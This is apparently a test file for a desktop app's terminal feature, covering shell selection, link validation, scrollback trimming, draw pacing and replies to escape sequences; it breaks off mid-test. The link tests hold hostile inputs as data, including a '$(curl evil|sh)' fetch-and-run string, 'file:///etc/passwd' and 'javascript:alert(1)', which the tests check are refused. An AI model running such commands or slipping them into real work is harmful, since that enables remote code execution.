import { describe, expect, test } from "bun:test";
import { createQuitGuard } from "../src/bun/quit-guard";
import {
	SCROLLBACK_LIMIT, clampTerminalSize, createPasteModeScanner, createScrollback, describeQuitRequest, describeTerminalExit, quitGroupsOf, isWebLink, partsOf, pickShell, pickWindowsShell, webLink,
	POWERSHELL_UTF8_SCRIPT, shellArguments,
} from "../src/shared/terminal";
import { Terminal } from "@xterm/xterm";
import { type Draw, type DrawPace, asksTerminal, createShownDraws, createTerminalFeed, mergeDraw } from "../src/mainview/terminal-feed";
import { createDrawWriter, muteReplies } from "../src/mainview/terminal-replies";
import { createModeTracker } from "../src/shared/terminal-modes";
import { clipboardKey, ctrlClipboardKey, closeTerminalLabel, describeTerminalState, newLineKey, opensLink, shellName } from "../src/mainview/terminal-format";
import { leftInAlternateScreen } from "../src/shared/terminal-redraw";
import { sequenceEnd, unfinishedSequence } from "../src/shared/terminal-sequences";

const keydown = (key: string, modifiers: Partial<Record<"ctrlKey" | "shiftKey" | "metaKey" | "altKey", boolean>> = {}) =>
	({ type: "keydown", key, ctrlKey: false, shiftKey: false, metaKey: false, altKey: false, ...modifiers });

describe("terminal rules", () => {
	test("a size is whole numbers within limits, and 80 by 24 for anything unreadable", () => {
		expect(clampTerminalSize(120.7, 40.2)).toEqual({ cols: 120, rows: 40 });
		expect(clampTerminalSize(0, -3)).toEqual({ cols: 1, rows: 1 });
		expect(clampTerminalSize(1e9, 1e9)).toEqual({ cols: 1000, rows: 500 });
		expect(clampTerminalSize("80", Number.NaN)).toEqual({ cols: 80, rows: 24 });
	});

	test("the shell is SHELL when it is a full path to an executable, otherwise /bin/sh", () => {
		const executable = (path: string) => path === "/usr/bin/zsh";
		expect(pickShell({ SHELL: "/usr/bin/zsh" }, executable)).toBe("/usr/bin/zsh");
		expect(pickShell({ SHELL: "zsh" }, executable)).toBe("/bin/sh");
		expect(pickShell({ SHELL: "/usr/bin/fish" }, executable)).toBe("/bin/sh");
		expect(pickShell({}, executable)).toBe("/bin/sh");
	});

	test("on Windows the shell is pwsh, else Windows PowerShell, else ComSpec, else cmd.exe from the system folder", () => {
		const PWSH = "C:\\Program Files\\PowerShell\\7\\pwsh.exe";
		const POWERSHELL = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe";
		const on = (...found: string[]) => (name: string) => found.find(path => path.toLowerCase().endsWith(`\\${name}`)) ?? null;
		const exists = (path: string) => path === "D:\\Tools\\cmd.exe";
		// SHELL is ignored: Git Bash sets it to a POSIX path.
		expect(pickWindowsShell({ SHELL: "/usr/bin/bash" }, on(PWSH, POWERSHELL), exists)).toBe(PWSH);
		expect(pickWindowsShell({}, on(POWERSHELL), exists)).toBe(POWERSHELL);
		expect(pickWindowsShell({ ComSpec: "D:\\Tools\\cmd.exe" }, on(), exists)).toBe("D:\\Tools\\cmd.exe");
		// A ComSpec that is not a full path, or not there, gives way to the system folder.
		expect(pickWindowsShell({ ComSpec: "cmd.exe", SystemRoot: "E:\\Win" }, on(), exists)).toBe("E:\\Win\\System32\\cmd.exe");
		expect(pickWindowsShell({ ComSpec: "C:\\gone\\cmd.exe" }, on(), exists)).toBe("C:\\Windows\\System32\\cmd.exe");
	});

	test("on Windows PowerShell starts with UTF-8 encodings and stays at its prompt; other shells start as they are (issue 1371)", () => {
		const PWSH = "C:\\Program Files\\PowerShell\\7\\pwsh.exe";
		const POWERSHELL = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\PowerShell.EXE";
		expect(shellArguments(PWSH, true)).toEqual([PWSH, "-NoExit", "-Command", POWERSHELL_UTF8_SCRIPT]);
		expect(shellArguments(POWERSHELL, true)).toEqual([POWERSHELL, "-NoExit", "-Command", POWERSHELL_UTF8_SCRIPT]);
		for (const shell of ["C:\\Windows\\System32\\cmd.exe", "C:\\Program Files\\Git\\bin\\bash.exe", "D:\\tools\\notpwsh.exe"]) expect(shellArguments(shell, true)).toEqual([shell]);
		// Elsewhere every shell starts as it is, even one named pwsh.
		expect(shellArguments("/usr/bin/pwsh", false)).toEqual(["/usr/bin/pwsh"]);
		expect(shellArguments("/bin/zsh", false)).toEqual(["/bin/zsh"]);
		// The console's input and output and native pipes, in UTF-8 without a byte order mark, quietly where not allowed.
		expect(POWERSHELL_UTF8_SCRIPT).toBe("try{[Console]::InputEncoding=[Console]::OutputEncoding=$OutputEncoding=[Text.UTF8Encoding]::new($false)}catch{}");
	});

	test("only http and https links are opened, as the URL parser writes them out", () => {
		expect(isWebLink("https://example.com/a?b=c")).toBe(true);
		expect(isWebLink("http://localhost:5173")).toBe(true);
		for (const link of ["file:///etc/passwd", "javascript:alert(1)", "ssh://host", "not a link", ""]) expect(isWebLink(link)).toBe(false);
		expect(webLink("http://x/$(id)`id`;rm")).toBe("http://x/$(id)%60id%60;rm");
	});

	test("a link with spaces or control characters around or in it is refused, not cleaned up", () => {
		for (const link of [" http://x/$(curl evil|sh)", "http://x/ a", "http://x/\n", "https://x/\u0007", "http://x/\u007f", "http://x\t"]) expect(webLink(link)).toBeNull();
	});

	test("scrollback keeps the end within its limit, and numbers every part", () => {
		const scrollback = createScrollback(10);
		expect(scrollback.append("abcd")).toBe(1);
		expect(scrollback.append("efgh")).toBe(2);
		expect(scrollback.snapshot()).toEqual({ data: "abcdefgh", seq: 2 });
		expect(scrollback.append("ijkl")).toBe(3);
		expect(scrollback.snapshot()).toEqual({ data: "efghijkl", seq: 3 });
		scrollback.append("0123456789XYZ");
		expect(scrollback.snapshot()).toEqual({ data: "3456789XYZ", seq: 4 });
		expect(SCROLLBACK_LIMIT).toBeGreaterThan(64 * 1024);
	});

	test("a replay that fills the limit loses about as much from its front as is printed after it, not all of it (issue 1121)", () => {
		const replay = Array.from({ length: SCROLLBACK_LIMIT / 16 }, (_, line) => `line ${String(line).padStart(9, "0")}\r\n`).join("").slice(0, SCROLLBACK_LIMIT);
		expect(replay.length).toBe(SCROLLBACK_LIMIT);
		const scrollback = createScrollback(SCROLLBACK_LIMIT, 7);
		expect(scrollback.append(replay)).toBe(8);
		expect(scrollback.snapshot()).toEqual({ data: replay, seq: 8 });
		const more = "x".repeat(300);
		expect(scrollback.append(more)).toBe(9);
		const { data, seq } = scrollback.snapshot();
		expect(seq).toBe(9);
		expect(data.length).toBeLessThanOrEqual(SCROLLBACK_LIMIT);
		expect(data.length).toBeGreaterThan(SCROLLBACK_LIMIT - 1024);
		expect((replay + more).endsWith(data)).toBe(true);
	});

	test("a character of two code units is not cut in half when the front of a replay is dropped (issue 1121)", () => {
		const scrollback = createScrollback(SCROLLBACK_LIMIT);
		scrollback.append(`a${"\u{1f600}".repeat(SCROLLBACK_LIMIT / 2 - 1)}b`);
		scrollback.append("c");
		const { data } = scrollback.snapshot();
		expect(data.length).toBeGreaterThan(SCROLLBACK_LIMIT - 2048);
		expect(data.isWellFormed()).toBe(true);
	});

	test("output is cut into parts that never split a surrogate pair", () => {
		expect(partsOf("abc", 10)).toEqual(["abc"]);
		const text = "a\u{1f333}b\u{1f333}c";
		const parts = partsOf(text, 2);
		expect(parts.join("")).toBe(text);
		for (const part of parts) expect(part).not.toMatch(/^[\udc00-\udfff]|[\ud800-\udbff]$/);
	});

	test("how a session ended, in words", () => {
		expect(describeTerminalExit({ kind: "exited", exitCode: 0, signal: null })).toBe("Exited with code 0");
		expect(describeTerminalExit({ kind: "exited", exitCode: null, signal: "SIGKILL" })).toBe("Stopped by SIGKILL");
		expect(describeTerminalState({ state: { kind: "running" } })).toBe("Running");
		expect(closeTerminalLabel({ name: "Terminal 2", state: { kind: "running" } })).toBe("Close Terminal 2 and end its processes");
		expect(closeTerminalLabel({ name: "build", state: { kind: "exited", exitCode: 1, signal: null } })).toBe("Dismiss build");
		expect(shellName("/usr/bin/zsh")).toBe("zsh");
	});

	test("the question before quitting counts the terminals", () => {
		expect(describeQuitRequest(1).text).toBe("A session is still running. Quitting stops it and everything running in it. It opens again when Timber does, and an agent goes back to its conversation.");
		expect(describeQuitRequest(3).text).toBe("3 sessions are still running. Quitting stops them and everything running in them. They open again when Timber does, and agents go back to their conversations.");
	});

	test("the question before quitting says what a multiplexer does, and what does not open again (issue 1115)", () => {
		const text = (live: number, multiplexers = 0, notSaved = 0) => describeQuitRequest(live, 0, { multiplexers, notSaved }).text;
		expect(text(1, 1)).toBe("A session is still running. Quitting closes its tab, and what runs in the multiplexer keeps running. Its tab opens again when Timber does and attaches to it.");
		expect(text(2, 2)).toBe("2 sessions are still running. Quitting closes their tabs, and what runs in the multiplexers keeps running. Their tabs open again when Timber does and attach to them.");
		expect(text(5, 1)).toBe("5 sessions are still running. Quitting stops them and everything running in them, but what runs in a multiplexer keeps running. They open again when Timber does, and agents go back to their conversations.");
		expect(text(1, 0, 1)).toBe("A session is still running. Quitting stops it and everything running in it. It does not open again: it runs a Timber command, an editor, or a sign-in.");
		expect(text(2, 0, 2)).toEndWith("They do not open again: they run Timber commands, editors, or sign-ins.");
		expect(text(3, 0, 1)).toEndWith("and agents go back to their conversations, except 1 that runs a Timber command, an editor, or a sign-in.");
		expect(text(2, 1, 1)).toEndWith("but what runs in a multiplexer keeps running. They open again when Timber does, except 1 that runs a Timber command, an editor, or a sign-in.");
		expect(text(4, 1, 2)).toEndWith("but what runs in a multiplexer keeps running. They open again when Timber does, and agents go back to their conversations, except 2 that run a Timber command, an editor, or a sign-in.");
	});

	test("the quit question counts only running sessions of the app, and leaves out what there is none of (issue 1115)", () => {
		const session = (kind: "terminal" | "agent" | "timber" | "editor" | "multiplexer" | "sign-in", more = {}) => ({ kind, state: { kind: "running" as const }, ...more });
		expect(quitGroupsOf([session("terminal"), session("agent", { kept: true })])).toEqual({});
		expect(quitGroupsOf([session("multiplexer"), session("multiplexer", { state: { kind: "exited", exitCode: 0, signal: null } }), session("timber"), session("editor"), session("sign-in")])).toEqual({ multiplexers: 1, notSaved: 3 });
	});
});

describe("the feed of one session", () => {
	test("parts before the snapshot wait, and those it holds are dropped", () => {
		const feed = createTerminalFeed();
		expect(feed.receive({ seq: 3, data: "c" })).toBeNull();
		expect(feed.receive({ seq: 4, data: "d" })).toBeNull();
		expect(feed.begin({ data: "abc", seq: 3 })).toEqual({ data: "abcd", seq: 4, reset: true });
		expect(feed.receive({ seq: 4, data: "d" })).toBeNull();
		expect(feed.receive({ seq: 5, data: "e" })).toEqual({ data: "e", seq: 5, reset: false });
	});

	test("a session that is gone draws nothing new, and a reset part replaces what was drawn", () => {
		const gone = createTerminalFeed();
		expect(gone.begin(null)).toEqual({ data: "", seq: 0, reset: true });
		const feed = createTerminalFeed();
		feed.receive({ seq: 2, data: "b" });
		feed.receive({ seq: 9, data: "kept", reset: true });
		feed.receive({ seq: 10, data: "!" });
		expect(feed.begin({ data: "ab", seq: 2 })).toEqual({ data: "kept!", seq: 10, reset: true });
		expect(feed.receive({ seq: 20, data: "end", reset: true })).toEqual({ data: "end", seq: 20, reset: true });
	});
});

/** A drawn terminal's draws over a pretend session: what it wrote, and the parts the test sends it (issue 604). */
function pretendShownDraws(limit = 100, pace?: DrawPace) {
	const written: { draw: Draw; replay: boolean; done: () => void }[] = [];
	const acknowledged: number[] = [];
	let watches = 0;
	let stops = 0;
	let hear: ((draw: Draw, done: () => void) => void) | null = null;
	const draws = createShownDraws({
		watch(draw) {
			watches += 1;
			hear = draw;
			return () => {
				stops += 1;
				hear = null;
			};
		},
		write: (draw, replay, done) => void written.push({ draw, replay, done }),
		limit,
		...(pace ? { pace } : {}),
	});
	const print = (draw: Draw) => hear?.(draw, () => acknowledged.push(draw.seq));
	return { draws, written, acknowledged, print, counts: () => ({ watches, stops }) };
}

describe("a session's terminal off screen (issue 604)", () => {
	test("a later part is added to what was kept, and one that starts afresh replaces it", () => {
		expect(mergeDraw(null, { data: "a", seq: 1, reset: false })).toEqual({ data: "a", seq: 1, reset: false });
		expect(mergeDraw({ data: "a", seq: 1, reset: true }, { data: "b", seq: 2, reset: false })).toEqual({ data: "ab", seq: 2, reset: true });
		expect(mergeDraw({ data: "a", seq: 1, reset: false }, { data: "b", seq: 2, reset: true })).toEqual({ data: "b", seq: 2, reset: true });
	});

	test("it hears its session only once it shows, and draws each part as it comes while it shows", () => {
		const { draws, written, print, counts } = pretendShownDraws();
		expect(counts()).toEqual({ watches: 0, stops: 0 });
		let fitted = 0;
		draws.show(() => fitted++);
		expect(counts()).toEqual({ watches: 1, stops: 0 });
		expect(fitted).toBe(1);
		print({ data: "snapshot", seq: 3, reset: true });
		print({ data: "x", seq: 4, reset: false });
		// The first read is not muted: a program that just started waits for its answers.
		expect(written.map(({ draw, replay }) => [draw.data, replay])).toEqual([["snapshot", false], ["x", false]]);
	});

	test("off screen, nothing is drawn and each part is acknowledged at once; showing again draws what was kept in one part, then fits", () => {
		const { draws, written, acknowledged, print } = pretendShownDraws();
		draws.show(() => {});
		print({ data: "start", seq: 1, reset: true });
		draws.hide();
		print({ data: "a", seq: 2, reset: false });
		print({ data: "b", seq: 3, reset: false });
		expect(written).toHaveLength(1);
		expect(acknowledged).toEqual([2, 3]);
		let fitted = 0;
		draws.show(() => fitted++);
		expect(written.map(({ draw, replay }) => [draw, replay])).toEqual([[{ data: "start", seq: 1, reset: true }, false], [{ data: "ab", seq: 3, reset: false }, true]]);
		// It fits only once what was printed at the old size is drawn.
		expect(fitted).toBe(0);
		written[1]!.done();
		expect(fitted).toBe(1);
		// Shown again with nothing kept, it fits at once and draws nothing.
		draws.hide();
		draws.show(() => fitted++);
		draws.show(() => fitted++);
		expect(fitted).toBe(3);
		expect(written).toHaveLength(2);
	});

	test("the first read of the session, come while off screen, is drawn with its questions answered; what was printed off screen after a show is not", () => {
		const { draws, written, print } = pretendShownDraws();
		draws.show(() => {});
		draws.hide();
		print({ data: "snapshot", seq: 1, reset: true });
		draws.show(() => {});
		draws.hide();
		print({ data: "later", seq: 2, reset: false });
		draws.show(() => {});
		expect(written.map(({ draw, replay }) => [draw.data, replay])).toEqual([["snapshot", false], ["later", true]]);
	});

	test("a part that starts the screen afresh, such as a held-back session's, replaces what was kept", () => {
		const { draws, written, print } = pretendShownDraws();
		draws.show(() => {});
		draws.hide();
		print({ data: "old", seq: 1, reset: false });
		print({ data: "whole screen", seq: 5, reset: true });
		print({ data: "!", seq: 6, reset: false });
		draws.show(() => {});
		expect(written.map(({ draw, replay }) => [draw, replay])).toEqual([[{ data: "whole screen!", seq: 6, reset: true }, false]]);
	});

	test("past the limit, it stops hearing the session and drops what it kept; showing again reads the session afresh", () => {
		const { draws, written, acknowledged, print, counts } = pretendShownDraws(4);
		draws.show(() => {});
		draws.hide();
		print({ data: "abc", seq: 1, reset: false });
		print({ data: "de", seq: 2, reset: false });
		expect(counts()).toEqual({ watches: 1, stops: 1 });
		expect(acknowledged).toEqual([1, 2]);
		print({ data: "unheard", seq: 3, reset: false });
		let fitted = 0;
		draws.show(() => fitted++);
		expect(counts()).toEqual({ watches: 2, stops: 1 });
		expect(fitted).toBe(1);
		expect(written).toEqual([]);
		print({ data: "snapshot", seq: 3, reset: true });
		expect(written.map(({ draw, replay }) => [draw.data, replay])).toEqual([["snapshot", true]]);
	});

	test("stopped, it hears nothing more and draws nothing", () => {
		const { draws, written, print, counts } = pretendShownDraws();
		draws.show(() => {});
		draws.hide();
		print({ data: "a", seq: 1, reset: false });
		draws.stop();
		expect(counts()).toEqual({ watches: 1, stops: 1 });
		print({ data: "b", seq: 2, reset: false });
		expect(written).toEqual([]);
	});
});

/** A pretend timer for a paced terminal: `pass` ends the rest that runs, if one does. */
function pretendRest() {
	let waiting: (() => void) | null = null;
	let set = 0;
	const pace: DrawPace = {
		every: 250,
		later(milliseconds, run) {
			expect(milliseconds).toBe(250);
			set += 1;
			waiting = run;
			return () => {
				if (waiting === run) waiting = null;
			};
		},
	};
	return {
		pace,
		resting: () => waiting !== null,
		sets: () => set,
		pass() {
			const run = waiting;
			waiting = null;
			run?.();
		},
	};
}

/** A terminal shown in a pane that is not focused, its first read drawn. */
function unfocusedDraws() {
	const rest = pretendRest();
	const pretend = pretendShownDraws(100, rest.pace);
	pretend.draws.show(() => {});
	pretend.draws.focus(false);
	pretend.print({ data: "snapshot", seq: 1, reset: true });
	return { ...pretend, rest };
}

const drawn = (written: { draw: Draw; replay: boolean }[]) => written.map(({ draw, replay }) => [draw.data, replay]);

describe("a terminal in a pane that is not focused (issue 842)", () => {
	test("it draws a part at once, then holds what comes while it rests and draws it in one part when the rest ends", () => {
		const { written, print, rest } = unfocusedDraws();
		expect(drawn(written)).toEqual([["snapshot", false]]);
		expect(rest.resting()).toBe(true);
		print({ data: "a", seq: 2, reset: false });
		print({ data: "b", seq: 3, reset: false });
		expect(written).toHaveLength(1);
		rest.pass();
		expect(written.map(({ draw, replay }) => [draw, replay])).toEqual([[{ data: "snapshot", seq: 1, reset: true }, false], [{ data: "ab", seq: 3, reset: false }, false]]);
		// It drew, so it rests again; a rest with nothing held ends it, and the next part is drawn at once.
		expect(rest.resting()).toBe(true);
		rest.pass();
		expect(rest.resting()).toBe(false);
		print({ data: "c", seq: 4, reset: false });
		expect(drawn(written).at(-1)).toEqual(["c", false]);
		expect(rest.resting()).toBe(true);
	});

	test("held parts are acknowledged only once they are drawn, so the engine can still hold back a flood", () => {
		const { written, acknowledged, print, rest } = unfocusedDraws();
		written[0]!.done();
		print({ data: "a", seq: 2, reset: false });
		print({ data: "b", seq: 3, reset: false });
		expect(acknowledged).toEqual([1]);
		rest.pass();
		expect(acknowledged).toEqual([1]);
		written[1]!.done();
		// The last part's acknowledgement says every part up to it was drawn.
		expect(acknowledged).toEqual([1, 3]);
	});

	test("the focused pane draws every part as it comes, with no rest", () => {
		const rest = pretendRest();
		const { draws, written, print } = pretendShownDraws(100, rest.pace);
		draws.show(() => {});
		print({ data: "snapshot", seq: 1, reset: true });
		print({ data: "a", seq: 2, reset: false });
		print({ data: "b", seq: 3, reset: false });
		expect(drawn(written)).toEqual([["snapshot", false], ["a", false], ["b", false]]);
		expect(rest.sets()).toBe(0);
	});

	test("focusing the pane draws what is held at once and ends the rest", () => {
		const { draws, written, print, rest } = unfocusedDraws();
		print({ data: "latest", seq: 2, reset: false });
		draws.focus(true);
		expect(drawn(written)).toEqual([["snapshot", false], ["latest", false]]);
		expect(rest.resting()).toBe(false);
		print({ data: "typed", seq: 3, reset: false });
		expect(drawn(written).at(-1)).toEqual(["typed", false]);
	});

	test("taking it off screen draws what is held at once, as printed, and then keeps parts as any terminal off screen does", () => {
		const { draws, written, acknowledged, print, rest } = unfocusedDraws();
		print({ data: "a", seq: 2, reset: false });
		draws.hide();
		expect(drawn(written)).toEqual([["snapshot", false], ["a", false]]);
		expect(rest.resting()).toBe(false);
		print({ data: "b", seq: 3, reset: false });
		expect(acknowledged).toEqual([3]);
		draws.show(() => {});
		expect(drawn(written).at(-1)).toEqual(["b", true]);
	});

	test("a part that starts the screen afresh replaces what is held and is drawn at once", () => {
		const { written, print, rest } = unfocusedDraws();
		print({ data: "old", seq: 2, reset: false });
		print({ data: "whole screen", seq: 9, reset: true });
		expect(written.map(({ draw }) => draw)).toEqual([{ data: "snapshot", seq: 1, reset: true }, { data: "whole screen", seq: 9, reset: true }]);
		rest.pass();
		expect(written).toHaveLength(2);
	});

	test("a part that asks the terminal a question is drawn at once, after what was held, so the program gets its answer in time", () => {
		const { written, print } = unfocusedDraws();
		print({ data: "a", seq: 2, reset: false });
		print({ data: "where?\x1b[6n", seq: 3, reset: false });
		expect(drawn(written)).toEqual([["snapshot", false], ["a", false], ["where?\x1b[6n", false]]);
	});

	test("stopped, it drops what is held and ends the rest", () => {
		const { draws, written, print, rest } = unfocusedDraws();
		print({ data: "a", seq: 2, reset: false });
		draws.stop();
		expect(rest.resting()).toBe(false);
		rest.pass();
		expect(written).toHaveLength(1);
	});

	test("without a pace, a terminal draws as a focused one whatever its pane", () => {
		const { draws, written, print } = pretendShownDraws();
		draws.show(() => {});
		draws.focus(false);
		print({ data: "a", seq: 1, reset: true });
		print({ data: "b", seq: 2, reset: false });
		expect(drawn(written)).toEqual([["a", false], ["b", false]]);
	});

	test("text asks the terminal a question exactly when the window would mute its answer (./terminal-replies.ts)", async () => {
		const samples = [
			"\x1b[c", "\x1b[0c", "\x1b[>c", "\x1b[5n", "\x1b[6n", "\x1b[?6n", "\x1b[2004$p", "\x1b[?2004$p", "\x1bP$qm\x1b\\",
			"\x1b]10;?\x07", "\x1b]11;?\x1b\\", "\x1b]12;?\x07", "\x1b]4;1;?\x07", "\x1b]4;1;#ffffff;2;?\x07",
			"plain text", "\x1b[2K", "\x1b[1;32m", "\x1b[?2004h", "\x1b]11;#000000\x07", "\x1b]4;1;#ffffff\x07", "\x1b]0;title?\x07", "\x1b[1A",
		];
		for (const sample of samples) {
			const terminal = new Terminal({ allowProposedApi: true });
			// Heard only when the muting handlers, registered after it and so asked first, let a color sequence through.
			let colorThrough = false;
			for (const code of [4, 10, 11, 12]) terminal.parser.registerOscHandler(code, () => (colorThrough = true));
			let mutedAsked = false;
			const stop = muteReplies(terminal.parser, () => (mutedAsked = true));
			await new Promise<void>(resolve => terminal.write(`text ${sample}`, resolve));
			const muted = /\x1b\](?:4|1[0-2]);/.test(sample) ? !colorThrough : mutedAsked;
			expect([sample, asksTerminal(`text ${sample}`)]).toEqual([sample, muted]);
			stop();
			terminal.dispose();
		}
	});
});

describe("questions in text drawn late (issue 604)", () => {
	const drawn = (terminal: Terminal, data: string) => new Promise<void>(resolve => terminal.write(data, resolve));

	test("xterm answers a program's questions, except in text a muted terminal draws, and still draws the rest", async () => {
		const terminal = new Terminal({ allowProposedApi: true });
		const answers: string[] = [];
		terminal.onData(data => answers.push(data));
		let muted = true;
		const stop = muteReplies(terminal.parser, () => muted);
		await drawn(terminal, "ab\x1b[6n\x1b[c\x1b[>c\x1b[?6n\x1b[?2004$p\x1b]11;?\x07\x1bP$q m\x1b\\");
		expect(answers).toEqual([]);
		expect(terminal.buffer.active.getLine(0)!.translateToString(true)).toBe("ab");
		muted = false;
		await drawn(terminal, "\x1b[6n");
		expect(answers).toEqual(["\x1b[1;3R"]);
		stop();
		muted = true;
		await drawn(terminal, "\x1b[6n");
		expect(answers).toHaveLength(2);
		terminal.dispose();
	});

	test("setting a color is never muted, only asking for one", async () => {
		const terminal = new Terminal({ allowProposedApi: true });
		const parser = { registerCsiHandler: terminal.parser.registerCsiHandler.bind(terminal.parser), registerDcsHandler: terminal.parser.registerDcsHandler.bind(terminal.parser), registerOscHandler: terminal.parser.registerOscHandler.bind(terminal.parser) };
		const heard: string[] = [];
		parser.registerOscHandler(11, data => {
			heard.push(data);
			return true;
		});
		muteReplies(parser, () => true);
		await drawn(terminal, "\x1b]11;#000000\x07\x1b]11;?\x07");
		// The setting reached the handler under the mute; the question stopped at the mute.
		expect(heard).toEqual(["#000000"]);
		terminal.dispose();
	});
});

describe("drawing late text on a real xterm (issue 604)", () => {
	test("a replayed part goes unanswered, and the live parts queued around it are answered", async () => {
		const terminal = new Terminal({ allowProposedApi: true });
		const answers: string[] = [];
		terminal.onData(data => answers.push(data));
		const writer = createDrawWriter(terminal);
		const drawn = (draw: Draw, replay: boolean) => new Promise<void>(resolve => writer.write(draw, replay, resolve));
		// Queued back to back, as parts arrive: only the replayed one is muted.
		const all = Promise.all([
			drawn({ data: "\x1b[6n", seq: 1, reset: false }, false),
			drawn({ data: "old\x1b[6n\x1b[c", seq: 2, reset: false }, true),
			drawn({ data: "\x1b[6n", seq: 3, reset: false }, false),
		]);
		await all;
		expect(answers).toEqual(["\x1b[1;1R", "\x1b[1;4R"]);
		await drawn({ data: "fresh", seq: 4, reset: true }, true);
		expect(terminal.buffer.active.getLine(0)!.translateToString(true)).toBe("fresh");
		writer.dispose();
		terminal.dispose();
	});
});

describe("terminal modes the dropped text left (issue 604)", () => {
	test("each mode set is put back, a sequence cut between parts is read whole, and a full reset forgets them", () => {
		const modes = createModeTracker();
		expect(modes.restore()).toBe("");
		modes.read("a\x1b[?2004h\x1b[?1049h\x1b[?1000;1006h\x1b[?25l\x1b[?12");
		modes.read("h\x1b[?1000l\x1b");
		modes.read("[?1004h");
		expect(modes.restore()).toBe("\x1b[?25l\x1b[?1047h\x1b[?1004h\x1b[?1006h\x1b[?2004h");
		modes.read("\x1bc\x1b[?1h");
		expect(modes.restore()).toBe("\x1b[?1h");
	});

	test("turning off any mouse tracking mode turns tracking off, and a cut sequence goes on into what follows", () => {
		const modes = createModeTracker();
		modes.read("\x1b[?1002h\x1b[?1000l");
		expect(modes.restore()).toBe("");
		modes.read("\x1b[?1003h\x1b[?10");
		expect(modes.restore()).toBe("\x1b[?1003h\x1b[?10");
	});

	test("the dropped text is read in the order printed, and a mode sequence cut where the kept text starts is still put back", () => {
		const oversize = createScrollback(10);
		oversize.append("\x1b[?1049h");
		oversize.append("\x1b[?1049l01234567890123456789");
		expect(oversize.snapshot().data).toBe("0123456789");
		const cut = createScrollback(10);
		cut.append("abcdefg\x1b[?10");
		cut.append("49h1234567");
		expect(cut.snapshot().data).toBe("\x1b[?1047h1234567");
	});

	test("the modes in the dropped front of a full replay are put back, wherever a sequence lies in it (issue 1121)", () => {
		// The host's replay begins with the modes its own dropped text left, so it can be a little over the limit.
		const start = "\x1b[?1047h";
		// Every place a sequence can lie around the first few cuts, so one is cut in each way.
		for (let before = 1000; before < 1040; before += 1) {
			const scrollback = createScrollback();
			const front = `${"a".repeat(before)}\x1b[?2004h`;
			scrollback.append(start + front + "b".repeat(SCROLLBACK_LIMIT - front.length));
			scrollback.append("c".repeat(3000));
			const { data } = scrollback.snapshot();
			expect(data).toMatch(/^\x1b\[\?1047h\x1b\[\?2004hb+c{3000}$/);
			expect(data.length).toBeGreaterThan(SCROLLBACK_LIMIT - 1024);
		}
		// The front that is kept starts inside the sequence: the rest of it goes too, and its mode is put back.
		for (let before = 1017; before < 1024; before += 1) {
			const scrollback = createScrollback();
			const front = `${"a".repeat(before)}\x1b[?2004h`;
			scrollback.append(front + "b".repeat(SCROLLBACK_LIMIT - front.length));
			scrollback.append("c");
			expect(scrollback.snapshot().data).toMatch(/^\x1b\[\?2004hb+c$/);
		}
	});

	test("a snapshot past the limit starts in the modes the dropped text left, so a fresh xterm drawing it is in them", async () => {
		const scrollback = createScrollback(10);
		scrollback.append("\x1b[?2004h\x1b[?1049h");
		scrollback.append("0123456789");
		const snapshot = scrollback.snapshot();
		expect(snapshot.data).toBe("\x1b[?1047h\x1b[?2004h0123456789");
		const terminal = new Terminal({ allowProposedApi: true });
		await new Promise<void>(resolve => terminal.write(snapshot.data, resolve));
		expect(terminal.modes.bracketedPasteMode).toBe(true);
		expect(terminal.buffer.active.type).toBe("alternate");
		expect(leftInAlternateScreen(snapshot.data)).toBe(true);
		terminal.dispose();
	});
});

describe("history cut inside a sequence (issue 1122)", () => {
	// Escape sequences and the text between them, as a program colors and marks a line.
	const parts = [
		"\x1b[38;2;15;119;87m", "word", "\x1b[0m", " one ", "\x1b]0;a title\x07", "two ", "\x1b]8;;https://example.com/a\x1b\\", "link", "\x1b]8;;\x1b\\",
		"\x1bP1$r0m\x1b\\", " three", "\x1b_Ga=q;AAAA\x1b\\", "\x1b(B", " \u{1f600}\u{1f600} ", "\x1b[?2004h", "four", "\x1b[1;32m", "five", "\x1b[m",
	];
	const line = parts.join("");
	/** What a terminal shows of the line after a cut at `cut`: the text from there, without the rest of a sequence or half a character. */
	const shownFrom = (cut: number) => {
		let at = 0;
		return parts.map(part => {
			const skip = Math.max(0, cut - at);
			at += part.length;
			return part.startsWith("\x1b") ? "" : part.slice(skip).replace(/^[\udc00-\udfff]/, "");
		}).join("");
	};
	/** The first row a fresh xterm shows after drawing this, and whether bracketed paste is on. */
	const draw = async (data: string) => {
		const terminal = new Terminal({ allowProposedApi: true, cols: 200, rows: 4 });
		await new Promise<void>(resolve => terminal.write(data, resolve));
		const drawn = { row: terminal.buffer.active.getLine(0)!.translateToString(true), paste: terminal.modes.bracketedPasteMode };
		terminal.dispose();
		return drawn;
	};
	/** Each way a cut can fall at `cut` in the line, and what is printed after it. */
	const ways: Record<string, { after: string; history: (cut: number) => string }> = {
		"inside a part longer than the limit": {
			after: "",
			history: cut => {
				const scrollback = createScrollback(line.length - cut);
				scrollback.append(line);
				return scrollback.snapshot().data;
			},
		},
		"where a dropped piece ends": {
			after: "x",
			history: cut => {
				const scrollback = createScrollback(line.length);
				for (const part of [line.slice(0, cut), line.slice(cut), "x"]) scrollback.append(part);
				return scrollback.snapshot().data;
			},
		},
		"in output of one code unit at a time": {
			after: "",
			history: cut => {
				const scrollback = createScrollback(line.length - cut);
				for (let at = 0; at < line.length; at++) scrollback.append(line[at]!);
				return scrollback.snapshot().data;
			},
		},
	};

	for (const [way, { after, history }] of Object.entries(ways)) {
		test(`a cut at every place in a colored line draws no leftovers, and keeps the modes: ${way}`, async () => {
			for (let cut = 1; cut < line.length; cut++) {
				const data = history(cut);
				expect({ cut, wellFormed: data.isWellFormed(), ...await draw(data) }).toEqual({ cut, wellFormed: true, row: `${shownFrom(cut)}${after}`.trimEnd(), paste: true });
			}
		});
	}

	test("an ESC that ends the cut sequence stays, with the sequence it starts", () => {
		const scrollback = createScrollback(8);
		scrollback.append("abc\x1b[3");
		scrollback.append("\x1b[0mtext");
		expect(scrollback.snapshot().data).toBe("\x1b[0mtext");
	});

	test("a sequence still open where the kept text runs out goes on being dropped in what is printed next", () => {
		const scrollback = createScrollback(8);
		scrollback.append("\x1b]0;a long ti");
		expect(scrollback.snapshot().data).toBe("");
		scrollback.append("tle\x07ok");
		expect(scrollback.snapshot().data).toBe("ok");
	});

	test("a sequence ends where xterm ends it", () => {
		const ends: [open: string, text: string, end: number][] = [
			["\x1b[", "38;2;1;2;3mx", 11],
